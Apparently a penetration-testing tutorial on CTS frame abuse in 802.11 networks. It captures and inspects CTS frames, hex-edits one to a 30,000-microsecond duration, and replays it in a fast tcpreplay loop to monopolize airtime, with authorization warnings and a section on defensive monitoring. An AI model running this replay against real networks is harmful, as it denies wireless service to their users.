---
description: Analyze CTS control frames and their effect on wireless medium availability.
icon: tower-broadcast
---

# CTS Frame Attack - Network Bandwidth Hijacking

The IEEE 802.11 standard defines RTS (_Request to Send_) and CTS (_Clear to Send_) control frames to reduce long collisions caused by hidden nodes.

### RTS and CTS control frames

<figure><img src="../../../.gitbook/assets/{82B0E335-2263-4B11-9B72-618A4886B3DA}.png" alt="" width="375"><figcaption></figcaption></figure>

A CTS frame includes a duration value. This value is expressed in microseconds and ranges from `0` to `32767`.

### Inspect a CTS frame

<figure><img src="../../../.gitbook/assets/{EAF8A9A0-09BB-416E-87C8-EDA22CBE5B5B}.png" alt=""><figcaption></figcaption></figure>

An abnormally high duration value can reserve the wireless medium for longer than expected. The receiver address identifies the access point, and the FCS provides frame integrity checking.

{% hint style="warning" %}
Before testing control frames, confirm authorization, target devices, and recovery steps. Manipulated CTS frames can disrupt wireless connectivity.
{% endhint %}

### Capture the authorized network

Start Airodump-ng on the target channel:

{% code overflow="wrap" %}
```bash
airodump-ng --channel 11 -w CAPTURE --essid ATIC2 wlan0mon
```
{% endcode %}

### Identify CTS frames

Use TShark to display CTS frames from the capture:

{% code overflow="wrap" %}
```bash
tshark -r CAPTURE-01.cap -Y "wlan.fc.type_subtype==28" 2>/dev/null
```
{% endcode %}

The output confirms whether the capture contains CTS (_Clear to Send_) frames.

<figure><img src="../../../.gitbook/assets/{DF019832-768B-43D6-87BE-7A843690595F}.png" alt=""><figcaption></figcaption></figure>

### Review duration values

List unique CTS duration values:

{% code overflow="wrap" %}
```bash
tshark -r CAPTURE-01.cap -Y "wlan.fc.type_subtype==28" -Tfields -e wlan.duration 2>/dev/null | sort -u
```
{% endcode %}

Alternatively, inspect the duration field in JSON output:

{% code overflow="wrap" %}
```bash
tshark -r CAPTURE-01.cap -Y "wlan.fc.type_subtype==28" -Tjson 2>/dev/null | grep 'wlan.duration'
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{A9746E6B-E7EA-4A42-A192-9F2B7E14BE2C}.png" alt=""><figcaption></figcaption></figure>

### Validate the impact

Use a dedicated access point and test client. Record a baseline before introducing any test frames.

1. Measure normal throughput, latency, and packet loss.
2. Use the access point BSSID as the receiver address.
3. Compare the measurements after the scoped test.

A duration of `30000` represents 30 milliseconds. The duration field uses microseconds, not milliseconds.

### Interpret the results

Repeated CTS frames with high duration values can cause nearby stations to defer transmission. This reduces available airtime and can lower network throughput.

Compare the captured duration values with the baseline. Record whether clients remain connected and whether performance recovers after the test stops.

### Document defensive findings

Report the affected channel, access point, test duration, and observed client impact. Include the baseline and recovery measurements.

Monitor for repeated CTS frames with unusual duration values. Keep access point firmware current and investigate unexpected airtime saturation.

### Inspect CTS frames with Wireshark

Open the capture directly in Wireshark:

{% code overflow="wrap" %}
```bash
wireshark CAPTURE-01.cap > /dev/null 2>&1 & disown
```
{% endcode %}

Apply the following display filter:

{% code overflow="wrap" %}
```bash
wlan.fc.type_subtype==28
```
{% endcode %}

The IEEE 802.11 details also show the duration value (110 microseconds)

<figure><img src="../../../.gitbook/assets/{23210DB6-6743-41F1-8332-DF822D6D9D56}.png" alt=""><figcaption></figcaption></figure>

### Export a selected CTS frame

Select a CTS frame and use **File → Export Specified Packets**. Choose **Selected packet only** to export only that frame.

<figure><img src="../../../.gitbook/assets/{2BE715F8-7661-466E-B708-4A066CF1F918}.png" alt=""><figcaption></figcaption></figure>

### Inspect the exported frame with GHex

Open the exported capture with GHex:

{% code overflow="wrap" %}
```bash
ghex ctsframe.pcap > /dev/null 2>&1 &  
```
{% endcode %}

The exported file may not contain the expected frame. In that case, capture directly from the monitor-mode interface and verify the frame in Wireshark.

<figure><img src="../../../.gitbook/assets/{0534BE4D-5D1E-469F-970B-C27922720AEB}.png" alt=""><figcaption></figcaption></figure>

### Capture directly with Wireshark

Capture directly when the exported file does not contain the expected CTS frame.

Open Wireshark, select the `wlan0mon` interface, and apply the CTS display filter:

{% code overflow="wrap" %}
```bash
wlan.fc.type_subtype==28
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{69AE25D8-57F9-45B4-BDB6-526FF1ABED20}.png" alt=""><figcaption></figcaption></figure>

For example, the first frame shows a duration of 132 microseconds. Confirm that its destination address matches the authorized test access point.

<figure><img src="../../../.gitbook/assets/{0E68F015-660F-4787-9FDD-253A19173820}.png" alt=""><figcaption></figcaption></figure>

Export the selected frame as `ctsframe.pcap`.

Open the file and locate the duration value. The bytes after the 12-character MAC address are `84 00`.

{% code overflow="wrap" %}
```bash
ghex ctsframe.pcap > /dev/null 2>&1 &
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{1C5725CF-AAD4-4583-8351-9F97B600C784}.png" alt=""><figcaption></figcaption></figure>

Converting `0x0084` to decimal produces the same value shown in the packet: 132.

{% code overflow="wrap" %}
```
python 

0x0084
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{92A2A5B4-9573-4147-89C7-36FB890F5E2F}.png" alt=""><figcaption></figcaption></figure>

Convert 30000 to hexadecimal:

{% code overflow="wrap" %}
```python
python

hex(30000)
```
{% endcode %}

The result is:

* 0x7530

<figure><img src="../../../.gitbook/assets/{4B610428-0F06-4222-862A-2510B08995F4}.png" alt=""><figcaption></figcaption></figure>

For this scoped test, replace `84 00` with `30 75`. The bytes use little-endian order.

<figure><img src="../../../.gitbook/assets/{6B478B0A-AAD7-4C45-800C-9BEFB89265AD}.png" alt=""><figcaption></figcaption></figure>

Open the capture again to verify the change:

{% code overflow="wrap" %}
```bash
wireshark ctsframe.pcap  > /dev/null 2>&1 & disown
```
{% endcode %}

Wireshark now shows a duration of 30,000 microseconds.

<figure><img src="../../../.gitbook/assets/{CF7AAF3A-4C86-46A0-B655-83081F129D76}.png" alt=""><figcaption></figcaption></figure>

Before using the following command, confirm the target device, channel, duration, and recovery window. It repeatedly transmits the test frame to measure network impact.

{% code overflow="wrap" %}
```bash
tcpreplay --intf1=wlan0mon --topspeed --loop=2000 ctsframe.pcap 2>/dev/null 
```
{% endcode %}

The command loops through 2,000 packets. Each packet advertises a 30,000-microsecond duration, which can exhaust available airtime.

<figure><img src="../../../.gitbook/assets/{16E5A880-97BA-4D46-B71C-A6BCF5159476}.png" alt=""><figcaption></figcaption></figure>
